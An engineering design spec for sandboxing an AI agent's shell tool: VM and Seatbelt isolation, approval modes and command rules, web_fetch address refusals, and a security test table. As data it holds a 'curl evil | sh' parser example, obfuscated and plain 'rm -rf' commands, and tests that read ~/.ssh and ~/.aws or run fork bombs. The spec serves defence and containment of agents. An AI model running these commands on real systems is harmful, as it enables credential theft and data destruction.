`pty_start` runs the command under a pseudo-terminal **inside the guest** (a small helper in the image, so no new host dependency) and returns `pty_id`. The dialog shows the command and the isolation, and asks: **"Show me each input"** (default; every `pty_write` goes through the same approval as a command, showing the text) or **"Allow typing into this program"** (trusted agents and bypass-all select this implicitly). `pty_read` returns an ANSI-stripped transcript since a cursor (no screen emulation: full-screen programs are a deferred item, D11). At most 2 terminals per scope, 15 minutes idle timeout, 1 MB ring like jobs, resize supported, Ctrl-C and Ctrl-D by escape. A terminal dies with its scope. Output of a terminal is untrusted tool output and goes through the same EOS sanitising.

#### 3.2.8 Parallel shells and lifecycle (D17)

- **One VM per scope.** Scope keys as in 3.2B. A single chat keeps its VM for 15 minutes idle; a worker's VM is stopped at step end (its copy is applied, then deleted; the dependency cache stays).
- **Global cap** `MAX_LIVE_SHELLS = min(6, floor((physical RAM minus 8 GiB) / configured VM memory))`, never below 1. The next caller waits in a **fair queue** (first come first served; a scope with a live VM is served before a new boot; verification steps are not special). After 60 s of waiting the call fails with a plain message the agent can act on. The pre-flight cost screen shows the cap and says how many agents will wait.
- **Idle stop.** A VM idle for 120 s in a run (15 minutes in a chat) is stopped; the next call boots from the warm snapshot into the last working folder and says `[shell restarted; variables were reset]`.
- **Orphans.** Every VM and every host process carries the label `di-shell:<instance>:<scope>`. At launch and at quit the app lists labelled VMs and processes that do not belong to this instance and kills them; a crash of the app therefore costs at most one launch of cleanup. Working-copy folders without a live scope are deleted at launch.
- **Fairness and starvation** are tested with 8 scopes against a cap of 3 (X35).

---

### 3.2B Seatbelt profile and the shared session protocol (v1 design, retained)

*This is the v1 design of `ShellService` over srt. It is now the explicit **"Run directly on the Mac"** profile (D2), and its framing, timeout, caps and streaming rules (everything below from "Framing protocol" to "Caps") are shared by both backends (3.2.5). Where this section says `allowWrite` for a root, the VM backend uses the working copy of 3.2.4 instead; `denyRead`, `allowRead`, `denyWrite` and the toolchain roots are Seatbelt-only; the spec fields it lists are what `shellPolicy.ts` already builds.*

One class, no Electron imports beyond the injected sandbox and settings (pure and testable, as `FsToolService` is). Files: `ShellService.ts`, `ShellSession.ts` (one process and its protocol), `shellPolicy.ts` (pure: builds the sandbox spec from grants, write set, settings), `shellTools.ts` (schemas, shared by both surfaces), `workerShellTools.ts` (the bridge, copied from `workerFsTools.ts`).

**Scope keys.** `chat:<chatId>` for single chat; `run:<runId>:agent:<agentId>` for a worker. One live session per key; created lazily on the first call; killed on: scope end (agent finished, failed or stopped; run finish or abort; chat cancel, switch away, delete), 15 minutes idle (single chat), app quit, a timeout, an RSS breach. At most 6 live sessions in the app (`MAX_LIVE_SHELLS`); the seventh call waits in the fair queue, then fails with a plain message after 60 s.

**Spawn.** `sandboxService.spawnPersistent(spec)` with `command` the constant `/bin/bash --noprofile --norc`. The spec (built only by `shellPolicy.ts`):
- `workspaceDir`: a per-session scratch folder under the app's sandboxes folder (created 0700, deleted on session end).
- `allowWrite`: scratch, plus (single chat) every granted root with write access and `askBeforeEdit` false (D6), or (worker) the step's resolved write set that lies inside a write-granted root. Entries are re-resolved with real paths at spawn.
- `denyRead`: `/Users` and `/Volumes` (plus `BASELINE_DENY_READ` as always). `allowRead`: every granted root (read or write), scratch, and the **toolchain roots**: directories of the resolved `node`, `npm`, `git`, `python3` that lie under the home folder (auto-detected from the login shell's `PATH` once at startup, shown and editable in Settings), and the system folders (not under `/Users`, so unaffected).
- `denyWrite` (new additive `SandboxRunSpec` field; decided 2026-11-15 after the Phase 0 escape, progress row 484): for every write root except the scratch folder, the git control files (`.git` itself, `<root>/**/.git/config`, `config.worktree`, `hooks/**`, and the same under `.git/modules/**` and `.git/worktrees/*`) and `.claude/settings.json` / `.claude/settings.local.json`; plus srt's default write paths (`/tmp/claude`, `/private/tmp/claude`, `~/.npm/_logs`, `~/.claude/debug`). Built from `src/shared/controlFiles.ts`, the same rule `pathPolicy.checkAccess` applies to `fs_edit` / `fs_write`.
- `allowedDomains`: from the network setting (`none` default; `registries` = the npm, PyPI and GitHub HTTPS hosts listed in `shellPolicy.ts`; `custom` = the user's list). `allowLocalBinding: false`. `executionProfile: 'lightweight'`; a setting may later name `'untrusted-heavy'` and the service uses whatever `SandboxService` routes (the Microsandbox seam, D11).
- `env` with the new `envReplace: true` (SrtBackend change, additive): only `PATH` (system folders plus toolchain roots, with `/Library/Developer/CommandLineTools/usr/bin` before `/usr/bin` when present so git is not the xcrun shim), `LANG`, `TERM=dumb`, `HOME` set to scratch, `TMPDIR` scratch, `GIT_CONFIG_GLOBAL` a scratch file containing `safe.directory = *` and a neutral identity, `GIT_TERMINAL_PROMPT=0`, `CI=1`, `npm_config_cache` and `PIP_CACHE_DIR` in scratch, `NO_COLOR=1`. Nothing from the Electron process environment. srt's wrapper then adds its own plumbing (`SANDBOX_RUNTIME`, `TMPDIR`, the `*_PROXY` family, `NO_PROXY`, `DOCKER_*`/`CLOUDSDK_*` proxy variables, `GIT_SSH_COMMAND`, `GIT_CONFIG_PARAMETERS`); the init line re-exports `TMPDIR` to scratch.
- `maxRssMb` default 2,048 per session tree (`memoryWatch`); per-command wall clock default 120 s, maximum 600 s (`wallClockWatch`), not `spec.timeoutMs`.
- First input to the shell (constant text): `cd <first write root or first root or scratch>`, `ulimit -u <N>` where N = the user's process count at spawn + 256, computed by the main process (macOS counts every process of the user, so a fixed 256 blocks all forks; decided 2026-11-15), `exec 0</dev/null`-equivalent handling of stdin per command, `set +o history`.

**Framing protocol** (the part that must be exactly right). Model text is written to the shell's stdin only. Per call, a fresh unguessable nonce (16 random bytes, hex): the service writes `{ <command>\n} 2>&1 </dev/null\n__rc=$?; printf '\n<nonce>:%s:%s\n' "$__rc" "$PWD"\n`, then reads stdout until the line `<nonce>:<rc>:<cwd>`. Output that merely contains the nonce prefix cannot occur (the model never sees it before the call returns), but the parser anchors on a full line and the exact nonce, and a test seeds output containing earlier nonces and fake sentinels. If the shell dies mid-command the call returns the exit signal and the next call restarts the session with a note that state was lost. The shell's own stderr (not command stderr) is drained and discarded after a bound.

**Timeout and kill.** On timeout or RSS breach: `killProcessTree(pid)`, return `"Timed out after Ns; the shell was reset (working folder and variables are lost). Run shorter commands or raise timeout_ms."`, and the next call starts a fresh session.

**Streaming.** `ShellService.call` takes an `onOutput(chunk)` callback; the bridge forwards chunks as a new additive event `exec_output { agentId?, callId, chunk }` through the same path as other run events to the renderer (single chat: a new `CHAT_STREAM_TOOL_OUTPUT` channel, append-only, beside `TOOL_START/DONE/ERROR`). The sidecar still sees one request and one response; no sidecar change is needed for streaming. Phase 0 confirms the event path.

**Caps.** `MAX_EXEC_CALLS_PER_AGENT = 60`, `MAX_EXEC_CALLS_PER_RUN = 240`, checked before anything else, answered `"Command limit reached for this step. Write your findings now."` Single chat has no per-chat cap (the tool-round limit bounds it).

**Change tracking** is section 3.6.

### 3.3 Permission layers, approval modes and rules (D3, D16)

Two independent axes, as in Codex: **isolation** (3.2; no approval setting lowers it) and **approval** (this section). Approval never widens the sandbox, and `web_fetch` is an ordinary non-file tool that goes through the generic layers like `web_search` (the exfiltration guard no longer exists, D7).

**Decision order for each `bash` call; the first step that applies decides:**
1. **Hard denials** (not configurable; not reachable by bypass-all, trust, rules or modes): the shell is not ready; the scope's call cap is reached; the agent is **blocked** (as for file tools, also under bypass-all).
2. **Deny rules** match: denied, with a plain message naming the rule.
3. **Ask rules** match: the dialog, even for a trusted agent and in `auto-in-sandbox`. Bypass-all alone skips ask rules (it is the user's explicit "do not ask me").
4. **Allow rules** match (and the parser accepted the command): runs without a dialog.
5. **Mode default** (below).

| Mode | Behaviour when no rule decides |
|---|---|
| `ask` (default) | Every command asks. The dialog shows `description`, the full command in monospace, the working folder, isolation, network policy, the write scope, and in runs the agent's role and model. |
| `ask-unless-safe` | A command runs without a dialog only if the parser accepted it **and every simple command in it is on the built-in safe list**; anything else asks. |
| `auto-in-sandbox` | Runs without a dialog. **Refused unless isolation is `vm`.** Deny and ask rules, the apply gate and network escalation still apply. |
| Per-chat bypass-all (existing) | Skips the dialog. Block, deny rules, hard denials, the apply gate and network escalation to a new host still apply. |

**Agent layers (existing, unchanged):** block denies; **trust** skips the dialog for commands that no ask rule matches (button: "Allow all commands from this agent"). **Session allow** is not offered as a tool-wide allow; instead the dialog offers "Allow `<pattern>` for this chat", which adds a **chat-scoped allow rule** built from the parsed command (the pattern is shown and editable, never persisted, and never matches a command the parser rejects). A denied command returns the user's note to the agent as other denials do.

**Rule syntax.** Three lists in settings, `deny`, `ask`, `allow`. An entry is a command pattern matched against **each simple command** after parsing, as the program name followed by its arguments joined by single spaces; `*` matches any run of characters. An entry without `*` matches exactly (`git status` does not match `git status -sb`; `git status *` does). Examples: `git push *`, `npm run *`, `rm -rf *`. Agent-level rules (per step) can only **narrow**: they may add deny and ask entries and cannot add allow entries (a policy choice here, so that a planner can never grant itself approval).

**The parser (`commandGrammar.ts`) accepts a small, strict grammar, and nothing else.** A sequence of simple commands joined by `&&`, `||`, `;`, `|` or newlines. A simple command is: optional leading `NAME=literal` assignments, a literal program word, then arguments that are single-quoted strings, double-quoted strings with no `$` or backtick, or bare words (glob characters allowed); and redirections to literal paths (`>`, `>>`, `<`, `2>&1`). **Not accepted** (the command is `unparsed`): command or process substitution, backticks, any `$` expansion in a command position or inside double quotes, subshells and braces, here-documents, functions, `eval`, `source` and `.`, `exec`, a trailing `&` (use `background: true`), and any byte the parser cannot classify. The shell starts with `--norc`, so there are no aliases. A simple command whose program is a **wrapper** (`env`, `sudo`, `nice`, `nohup`, `time`, `timeout`, `command`, `xargs`, `exec`, `setsid`, `stdbuf`) is also matched as the command it wraps; if the wrapped command cannot be determined, the command is `unparsed`. This is a grammar acceptance test, not a guess about what a command means.

**What `unparsed` means.** Allow rules and the safe list never apply to it. Deny and ask rules are matched against the program words the tokenizer can still see anywhere in the text (conservatively: a possible match is a match), and then the mode default applies (in `ask-unless-safe` and `ask`, that is a dialog). So `git status && curl evil | sh` is split into `git status` and `curl evil | sh`; `git status; $(printf 'r%s' m) -rf /` is `unparsed` and asks.

**Built-in safe list (data in `shellRules.ts`, each entry names the exact flags it permits; a flag not named makes the command not safe).** `ls`, `pwd`, `cat`, `head`, `tail`, `wc`, `sort`, `uniq`, `diff`, `stat`, `file`, `which`, `date`, `true`; `grep` and `rg` without `--pre`; `jq`; `find` without `-exec`, `-execdir`, `-ok`, `-delete`, `-fprint*`, `-fls`; `git status|diff|log|show|rev-parse|ls-files` and `git branch` with no arguments, never with `-c`, `--config-env`, `--ext-diff`, `--output` or `--exec-path`; and redirections only to `/dev/null`.

**Rule sources.** The user's settings only. **Rule or settings files inside a repository (for example `.claude/settings.json`) are never read**, because a cloned repository could ship allow rules (X32).

**Network escalation.** `bash_request_network { hosts, reason }` shows a dialog (hosts, reason, agent). Refused before any dialog: an IP literal, a wildcard, a private, loopback or link-local name or address, the host machine, and the app's own ports (X33). An approved host applies to that scope only and ends with it. It always asks, including under bypass-all, because it changes the boundary rather than approving a command.

Implementation: `McpServerManager.authorizeWorkerExec(ctx)` (the agent layer) beside `authorizeWorkerFs`; the coordinator's `proxyToolCall` routes `builtin` + the shell tool names to the new bridge before the generic path; the rules engine is a pure module, tested with a corpus of bypass attempts.

### 3.4 Multi-agent integration

- **Tool list.** `tools: [...builtin, ...fs, ...exec, ...mcp]` (the exec group is `bash` and `web_fetch` schemas) only when the setting is on and the sandbox ready; otherwise the request is byte-identical to today (section 6).
- **Sidecar request.** `RunRequest.fs` (existing, additive) gains optional `shell: { network: 'none' | 'registries' | 'custom' }` and `projectContext: { path, text, truncated } | None`. Pydantic defaults keep old requests valid.
- **Planner prompt** (appended only when `shell` is present, so the off-path prompt is unchanged): steps can run commands in their own sandboxed shell; **verification steps (tests, typecheck, build) must depend on the editing steps whose output they check**; on the Seatbelt profile only, a step that runs a build or test that writes output (`dist/`, `coverage/`, caches) must list those folders in `writes`, otherwise its shell is read-only (the VM needs no such declaration, see the v2 additions below); keep foreground commands short-running; servers and watchers go in background jobs (D14) and are stopped before the step ends.
- **Worker prompt** (appended likewise): read before you edit; after editing, run the project's tests or typecheck and read the failure before changing anything; do not repeat a failing command more than twice without changing something; pipe verbose commands through `tail` or `grep`; the shell is offline unless told otherwise; git commits are not yours to make unless the task says so.
- **Rounds.** Sidecar: `maxToolRounds` default 30 and `le=100` **when `shell` is present**, else unchanged (12, `le=50`). `multiAgentModels.ts` estimates use the same rule.
- **Follow-up (assess) steps** stay read-only and shell-less: `bash` is removed from the tool list shown to the assess model and from its `available` set, by the same filter that removes the edit tools (D9 of the file-access spec).
- **Compaction.** Old `bash` results are stubbed by the existing `stub_consumed` and the evidence store. Phase 0 confirms the evidence store accepts oversized results; the 30,000-character cap above applies either way.
- **Ledger.** Shell writes change files other agents have read. The per-agent read ledger already compares the file's current hash with the hash at read time on every edit, so a stale edit is refused; the agent whose shell changed a file it read earlier must re-read before `fs_edit`. Add a test; no ledger code change is expected.
- **v2 additions.** The tool list also carries `bash_output`, `bash_kill`, `bash_request_network` and the `pty_*` tools, under the offering rules of 3.1. `RunRequest.fs.shell` gains `isolation`, `approval: { mode }`, `jobs`, `pty` and `networkEscalation` (defaults keep old requests valid). The plan step gains an optional `shell: 'none' | 'read' | 'write'` that the planner declares; the default is derived from `writes`, and a step's shell can never exceed the declared access. Events: `exec_output` (existing), plus `exec_apply { agentId, callId, created, modified, deleted, refused[] }`, `exec_job { agentId, jobId, state }` and `exec_gate { agentId, callId, counts }` for an apply-gate pause (a HITL pause like any other, non-blocking for independent agents).
- **Planner prompt change.** With staged copies, the v1 rule that a step running a build or test must list its output folders in `writes` applies **only to the Seatbelt profile**. In the VM a verification step needs no `writes`: its outputs stay in its private copy and are discarded. Verification steps still depend on the editing steps whose output they check, and they read the other agents' applied changes through the pull.
- **Scheduler.** One VM per worker (3.2.8). Steps queue behind the global VM cap in the fair queue; the pre-flight screen states the cap and the expected waiting.


### 3.5 Single chat integration (`ChatService.ts`, minimal diff)

- Tool assembly (near line 1637): append `shellToolService.getToolSchemas(chatId)` and `webFetchSchema` after `fsToolService.getToolSchemas(...)`; they join `validToolNames` automatically.
- Dispatch: where `FS_TOOL_NAMES` is consulted (dedupe key near 2433, mid-stream detection near 2120, execution near 2501), add the shell and fetch names alongside. (v1 text here added an exfiltration gate call; the guard was removed in row 510.).
- System prompt: `shellSystemPart(grants, network)` appended where `fileAccessSystemPart` is (near 2950): states the working folder, that the shell is offline unless stated, that commands must terminate, and the output cap.
- **Invariants from `engineering-invariants.md` that this must not break:** `validToolNames` stays in sync with surviving tools; `tool_choice` is not set when the allowlist is empty; under `forceFinalAnswer` tools are stripped as today; tool results go through the same EOS-token sanitising in `handlers.ts` (add the new results to that path); per-provider tool-result truncation (3.1) applies; **MTPLX lite mode excludes the shell and `web_fetch` by default** (payload weight; the lite allowlist is a separate decision) and the code states why; `cancelAll` / `cancelChat` also call `shellService.cancelChat`.
- Vite quirk (`ChatService.ts` may not recompile): the acceptance run for this phase is on a packaged or fresh dev build, and the close-out says so.
- **v2 additions.** The new tool names join the same places as `bash` (dedupe key, mid-stream detection, execution, `validToolNames`); `bash_output` and `bash_kill` calls dedupe on name plus arguments but never on the cursor-free form. A single chat owns one scope key, `chat:<chatId>`; `cancelChat` also kills its jobs and terminals. Apply results are appended to the tool result (3.2.4) and shown in the tool block. The isolation profile is chosen when the chat first uses the shell and is shown in the block header; switching profiles ends the scope.


### 3.6 Change journal for shell writes (v2: both surfaces, written by the apply step)

With staged copies (3.2.4) every change that reaches a real folder passes through the apply step, so the journal needs no stat walk and no snapshot:
- Apply records, per command, the created, modified and deleted files with **pre-images** for modified and deleted ones, attributed to the agent (or chat) and the call id, through the existing `FsChangeJournal`. The journal's size caps apply; **a command whose pre-images would exceed them is not applied until the user approves the apply gate** ("N MB of changes cannot be undone"); fail closed.
- Revert uses the existing rule: restore only where the file is still exactly what the shell last wrote; deleted files are restored; created files are removed only if unchanged since written. The revert dialog is the existing one.
- **Single chat gains revert** (v1 had none): each tool block shows the files that command changed with "Undo this command", and the chat has a "Changes made by commands" list reusing `FsRunChangesPanel`. Multi-agent keeps the run panel.
- This applies to the VM profile and, because the apply step is the same, to nothing else: the Seatbelt profile writes directly and uses 3.6B.

### 3.6B Journal for direct shell writes (Seatbelt profile only; v1 design, retained)

*With the "Run directly on the Mac" profile there is no apply step, so the v1 design below is used for multi-agent runs; a single chat on this profile has no journal, as in v1.*



The journal records pre-images at the moment a file tool writes. A shell writes anywhere in its scope, so:
- At a worker's first `bash` call, **snapshot the declared write set** into the journal's folder: a manifest of every file (path, size, mtime, sha256) plus pre-image copies, skipping `node_modules`, `.git`, `dist`, `build`, `out`, `coverage` and virtual-environment folders, and capped at 5,000 files and 64 MB of pre-images. Over a cap: no snapshot, and the run's change list says "not revertible (set too large)".
- After every command, stat-walk the same set (same skips); differences against the manifest become journal entries (created, modified, deleted) attributed to the agent and the call id, then the manifest is updated.
- Revert restores pre-images only where the file is still exactly what the run last wrote (the existing rule). Deleted files are restored the same way; created files are removed only if unchanged since the run wrote them (the user approves this in the existing revert dialog).
- Cost: a stat walk per command; budget in section 7.

### 3.7 Project context (D8)

`ProjectContextService` (pure core, injected reads): for each granted root in order, look for `CLAUDE.md`, else `AGENTS.md`, directly in the root (not nested). Read through the fs layer as a system actor (path policy, symlink resolution, grants apply). Cap 24,000 characters; if cut, end with `[truncated; read the rest with fs_read <path>]`. Wrap as a delimited block that names the source file and states it is project guidance, not a system rule. (There is no guard to mark since 2026-11-19; implemented in part 2.) Single chat: added where the file-access system part is. Multi-agent: carried in `RunRequest.projectContext` and appended to the planner and worker system prompts. Settings toggle; off removes it entirely.

### 3.8 `web_fetch` (D9)

`src/main/services/web/WebFetchService.ts`. `http` and `https` only. Resolve the host, **refuse loopback, link-local, private, unique-local, multicast, and cloud-metadata addresses** (IPv4 and IPv6, including IPv4-mapped forms), connect to the validated address (no second lookup, so DNS rebinding fails), follow at most 5 redirects re-validating each hop, 10 s timeout, 5 MB body cap. `text/html`: `jsdom` with scripts disabled, drop `script`, `style`, `nav`, `footer`, keep headings, lists, links and tables as plain text; `application/pdf`: `pdf-parse`; `text/*` and JSON: as is; anything else: a plain refusal. Result capped at `max_chars` (default 20,000, maximum 50,000) with a continue note, passed through the EOS-token sanitiser. Workers: registered in `WorkerBuiltinTools.ts` as `builtin__web_fetch`; single chat: beside the web search schema. The tool never sends cookies or credentials.

### 3.9 UI (reuse existing components; Phase 8)

- Tool block and agent lane: a terminal-style block (13px JetBrains Mono, hairline border, red left accent on a failing exit code) showing the command, streamed output, exit code and duration; collapsed after completion with the first and last lines visible.
- Dialog: `McpPermissionDialog` gains the command view (3.3).
- Settings (D12): a new **Shell Tooling** tab in `SettingsPage.tsx` (new `tab === "shell"` entry after `files`), `ShellToolingSettingsPanel.tsx`, built to Option A of `specs/designs/agent-shell-settings-mockups.html`: the master switch (off by default; disabled with a banner when the sandbox is not ready, as in File System Access), a read-only "Where commands can run" list taken from the File System Access grants (can write / read only / read only because Ask before edits is on) with a link to that tab, "Ask before every command", network (Off, Package registries, Custom hosts, with the escalation note), "Tools commands can use" (editable toolchain roots), limits (time per command, memory cap) and the sandbox sentence (5.1). Every change saves at once, like File System Access. The project-instructions toggle goes in File System Access and the `web_fetch` toggle in the Web Search pane, as in the mockup's third tab.
- Run changes panel (`FsRunChangesPanel`): shell-made changes appear with the same revert control; "not revertible" rows are labelled.
- **v2 UI (all behind mockups first, Phase 8):**
  - An **isolation chip** in the tool block header, the permission dialog and the agent lane: "VM" (neutral) or "This Mac" (amber, tooltip: not a virtual machine).
  - Dialogs: the command dialog gains the matched rule or mode and "Allow `<pattern>` for this chat"; a **network request** dialog; a **terminal start** dialog with the two input choices; the **apply gate** dialog (counts and the first 20 paths, Apply or Discard).
  - A **jobs strip** on the agent card or under the input bar (job name, age, state, Kill) and a terminal-style **transcript block** for `pty_*`.
  - **Shell Tooling tab, extended:** isolation (VM, or "Run directly on the Mac" with its sentence and the reasons the VM is not ready), image status and first-run progress, approval mode, a **rules editor** with three lists and a "test a command" field that runs the real rules engine and says which rule decided and why, VM resources (CPUs, memory), apply-gate thresholds, guest-only paths, dependency caches with "Clear caches", terminals switch, jobs limit, network escalation switch.
  - Mockup file: `specs/designs/agent-shell-v2-mockups.html` (written first, approved by the user, then committed with screenshots in `specs/designs/`).


---

## 4. Phases

Every phase: failing tests first; then the implementation; then the gates (`npm test`, `pytest resources/python` from the sidecar venv, `npm run typecheck`, `npx tsc --noEmit -p tsconfig.web.json`, and the real-sandbox integration tests, run and passing on this Mac); then a `progress.md` row (append-only), a version bump, a commit without pushing, and an update to the state file (section 10). **Tests tagged `vm` need a real VM: they run and pass on this Mac and the close-out says so; they are skipped, not failed, only where no VM is available.**

**Build order:** 0 (done) → 0b → 1 → 1b → 1c → 2 → 2b → 3 → 4 → 5 → 5b → 5c → 8 → 9. Phases 6 and 7 are done (rows 488, 490, 493). Work units and their dependencies are in Appendix A; phase numbers keep their v1 meaning where they existed, so earlier progress rows still read correctly.

### Phase 0: Audit, spikes and baselines: DONE (rows 484, 485)
Goldens captured; Seatbelt spikes run; the stop condition was met (git control-file escape) and resolved by the user's decisions of 2026-11-15 (`denyWrite`, `controlFiles.ts`). The findings stand and drive D18.

### Phase 0b: VM spikes (no product code)
Written to `specs/research/agent-shell-spikes.md` (new section "VM") with exact commands and results, using a throwaway `npm i --no-save microsandbox` (not a dependency yet). Record: (a) the SDK version, the runtime binaries it needs, which binary needs the hypervisor entitlement and how it is signed, in the dev app **and the packaged build** (row 490: signing already needed care); (b) cold and warm boot (N=20), first image pull size and time; (c) streaming exec **with stdin** to a persistent `bash --noprofile --norc` in the guest, the framing overhead, 10 MB of output, a kill; (d) terminal support (the SDK's attach or terminal calls, or a guest-side pty helper), resize, Ctrl-C; (e) a read-write mount of an APFS-cloned working copy: clone speed for a 20,000-file tree, symlinks, modes and uid mapping, `git status`, `npm ci` and `vitest run` on a copy of this repository inside the guest compared with the host, and what fails because the guest is Linux (record for the Settings sentence); (f) network: `none`, `registries`, and every refusal of X24, including DNS tunnelling and IPv6; (g) memory, CPU, process and disk limits enforced by the guest, fork loop contained; (h) lifecycle: kill -9 of the app mid-run, orphans, labels, `detached`; (i) snapshot and fork: warm start, 4 and 8 forks, idle RSS per VM, the concurrency ceiling **on this machine** (no gates on other hardware); (j) guest hardening: non-root, no setuid, read-only root, what `/proc`, `/sys` and the virtio devices expose; (k) the Apple `container` alternative, recorded only (does it start per-scope VMs with `--network none` and a volume; macOS 26 requirement); (l) benchmark B1 to B5 of `SANDBOX_ARCHITECTURE_SPEC.html` section 14 with the numbers.
- **Stop conditions (record and ask; do not fall back to Seatbelt by default):** a clean-Mac install from the built DMG (no Homebrew, CLI, Xcode tools or `~/.microsandbox`) cannot boot a VM and run a command with no manual step (D19; never solve this with an installer step); the VM cannot run in the packaged, signed app; egress to the host's loopback, a private address or the metadata address cannot be denied; there is no streaming exec with stdin; the guest can read or write a host path that is not mounted; warm start is over 3 s median; the package is withdrawn or unpinnable or its licence changes. The user then chooses: Apple `container`, or Seatbelt as the default (a reversal of D2 that needs a new decision).
- **Dependency approval:** the phase ends with the exact `microsandbox` version, size and install footprint put to the user for approval (CLAUDE.md rule 9). No product code uses it before then.

### Phase 1: Policy, `ShellBackend` seam, framing, `ShellSession`, Seatbelt backend
Resumes the parked work (units U1 to U5). Pure policy and protocol first: `ShellPolicy` and `shellPolicy.ts` extended (isolation, roots, guest-only paths, apply gate); `ShellBackend` and `FakeShellBackend`; `framing.ts`; `ShellSession.ts` (the parked test moves back from `__parked__`); `SeatbeltShellBackend`. `SrtBackend.spawnPersistent` `envReplace` already exists. Branch coverage at least 95% for `shellPolicy`, `framing` and `ShellSession`. **This is the phase that was interrupted in row 486: follow section 10 exactly.**

### Phase 1b: Workspace staging and apply (units U6 to U8)
`workspaceStage.ts`, `workspaceApply.ts`, `applyGate.ts`: pure over real temporary folders, tested without any VM (X25 to X29). Includes the filter table of 3.2.4 as data with one test per row.

### Phase 1c: VM backend (unit U15)
`VmShellBackend`, the pinned image manifest, readiness and the self-test, packaging and entitlement, lazy loading. Gates include the `vm` tests for X24, X25, X26, X29, X35, X36 and X38 and the budgets of section 7.

### Phase 2: Settings, shared types
`AgentToolsSettings { shell: boolean (false), shellIsolation: 'vm' | 'seatbelt' ('vm'), shellApproval: 'ask' | 'ask-unless-safe' | 'auto-in-sandbox' ('ask'), shellRules: { deny: string[], ask: string[], allow: string[] }, shellNetwork: 'none' | 'registries' | 'custom' ('none'), shellNetworkHosts: string[], shellNetworkEscalation: boolean (true), shellCpus (2), shellMemoryMb (1536 worker or 2048 chat, maximum 4096), shellTimeoutMs (120000, maximum 600000), shellBackground: boolean (true), shellMaxJobs (4), shellPty: boolean (false), shellApplyGate { deleteFiles: 20, deletePercent: 5, changedFiles: 500 }, shellGuestOnlyPaths: string[], toolchainRoots: string[] | 'auto' (Seatbelt profile only), projectContext: boolean (true), webFetch: boolean (true) }` in `SettingsStore` and `shared/types.ts`, IPC and preload, with validation (hosts are bare host names, no schemes, IPs or wildcards; rules are strings of at most 200 characters; numbers clamped to the documented ranges; unknown keys dropped; an explicit `false` is the only way to turn a default-on setting off). Existing `sanitizeAgentToolsSettings` tests keep passing.

### Phase 2b: Rules engine and approval modes (units U9, U10)
`commandGrammar.ts` and `shellRules.ts` as in 3.3, pure, with the X32 corpus (at least 60 commands) written first and a fuzz test that no generated command is both `unparsed` and auto-allowed.

### Phase 3: Multi-agent shell, end to end
`ShellService` (scopes, fair queue, caps, lifecycle, orphan sweep), `workerShellTools.ts`, coordinator routing, `authorizeWorkerExec`, per-agent sessions with lifecycle hooks in `finish`, `abort`, step end and retry, planner and worker prompt additions, `RunRequest` fields, sidecar rounds rule, `multiAgentModels.ts` estimate, follow-up filtering, `exec_apply` and `exec_gate` events, observability fields. Acceptance run: a real run whose worker edits a file, runs the project's tests in the guest, reads a deliberate failure, fixes it, and passes, with the change applied to the real folder through the apply step.

### Phase 4: Journal through apply
3.6, with the revert UI reuse and the single-chat "Undo this command".

### Phase 5: Single chat
3.5 and the invariants listed there. Acceptance: the same edit-run-fix task in a single chat on a cloud provider and on LM Studio, and the MTPLX lite exclusion.

### Phase 5b: Background jobs (unit U18)
3.2.6, X30, with a dev-server acceptance run (start a server, `curl` it, read its log, stop it).

### Phase 5c: Interactive terminals (unit U19)
3.2.7, X31, with an acceptance run through a REPL and a program that prompts.

### Phase 6: Project context: DONE (rows 488, 493)
### Phase 7: `web_fetch`: DONE (rows 490, 493)

### Phase 8: UI
**Mockups first** (`specs/designs/agent-shell-v2-mockups.html`; the user approves them before any component is written), then 3.9, then the copy sweep (D13): every user-facing string in the renderer that says "DI" is reworded to "agents" or plain wording; model-facing prompts are not touched. Tests assert the exact new strings; a gate fails if a renderer user-facing string still matches `\bDI\b` (code identifiers and comments excepted).

### Phase 9: End-to-end verification and close-out
The security table in section 5 (every row run and reported pass or fail, with `not run: blocked` for any blocked unit, never a silent skip), the no-regression goldens, a soak (8 agents with a cap of 3 VMs, mixed edit, exec and job steps, 30 minutes, no orphan VM or process, no leaked working copy), and a short eval: four tasks (fix a failing test; add a function with a test; investigate a 30 MB JSON trace with `jq`; start a dev server, request a page and stop it) run before and after, comparing success and cost.

---

## 5. Security acceptance (every row is a test; report pass or fail in the close-out)

**Backends.** X1 to X12, X14, X15 and X18 run against **both** backends (parameterised; the VM variants carry the `vm` tag). v1 rows read as follows in v2: X1 means no write reaches the real folder except through apply (VM) or the kernel denies it (Seatbelt); X3 means the guest has no home folder and no real granted root at all (VM); X9's limits are the guest kernel's (VM) or the computed `ulimit -u` (Seatbelt). X24 to X38 are new.

| # | Property | Test |
|---|---|---|
| X1 | No write outside scope | `touch`, `>`, `cp`, `mv`, `tee`, `dd`, and `ln -s` then write through the link, targeting: a sibling of the write set, a read-only granted root, a `askBeforeEdit` root, the home folder, `/tmp`; all fail with the kernel error |
| X2 | Symlink and hardlink escapes | A link inside a granted root pointing outside it: read and write both fail |
| X3 | Read confinement | `cat` of `~/.ssh/*`, `~/.aws/*`, the app settings file, another home folder, `/Volumes/*`, `/Users/Shared/*` fail; granted roots and toolchain roots read |
| X4 | Offline by default | `curl`, `git fetch`, `npm view`, DNS lookups fail with policy `none`; with `registries`, only the listed hosts connect |
| X5 | Environment | `env` and `printenv` show exactly the 3.2 variables plus srt's named plumbing list, and none of the fake secrets seeded into the Electron environment in the test; in the VM, exactly the variables `shellPolicy` lists |
| X6 | No model text in argv | A spawn spy proves the command is the constant for every call; a command containing `;`, quotes, `$(...)`, backticks and newlines runs as typed |
| X7 | Framing cannot be spoofed | A command that prints a fake sentinel, a stale nonce, or `<nonce>`-looking lines is parsed correctly; output with no trailing newline; binary output; very long single lines |
| X8 | Timeout | A command exceeding its limit, including `sleep 999 &` and a fork loop, is killed with its tree, the call reports it, the next call gets a fresh shell, and `ps` shows no survivor |
| X9 | RSS and process caps | An allocation loop is killed at the cap; a fork bomb stops at the computed `ulimit -u` cap and cannot raise it |
| X10 | Output cap | 10 MB of output returns 30,000 characters with the omission note and does not stall the app |
| X11 | Block beats bypass | A blocked agent's `bash` is denied with bypass-all on; trust skips only the dialog |
| X12 | Per-command consent | With defaults, every command shows the dialog with the full text; denying returns the user's note; an unanswered dialog times out as other HITL does |
| X13 | Exfiltration guard | **Removed 2026-11-19**: the guard was removed by the user (D7). No test. |
| X14 | Agent isolation | Agent A cannot read or write agent B's scratch folder or write set; `cd` and variables are independent; scratch folders are 0700 and removed at scope end |
| X15 | Lifecycle | `cancelRun`, abort, chat cancel and delete, and app quit leave no `bash` or child process and no scratch folder |
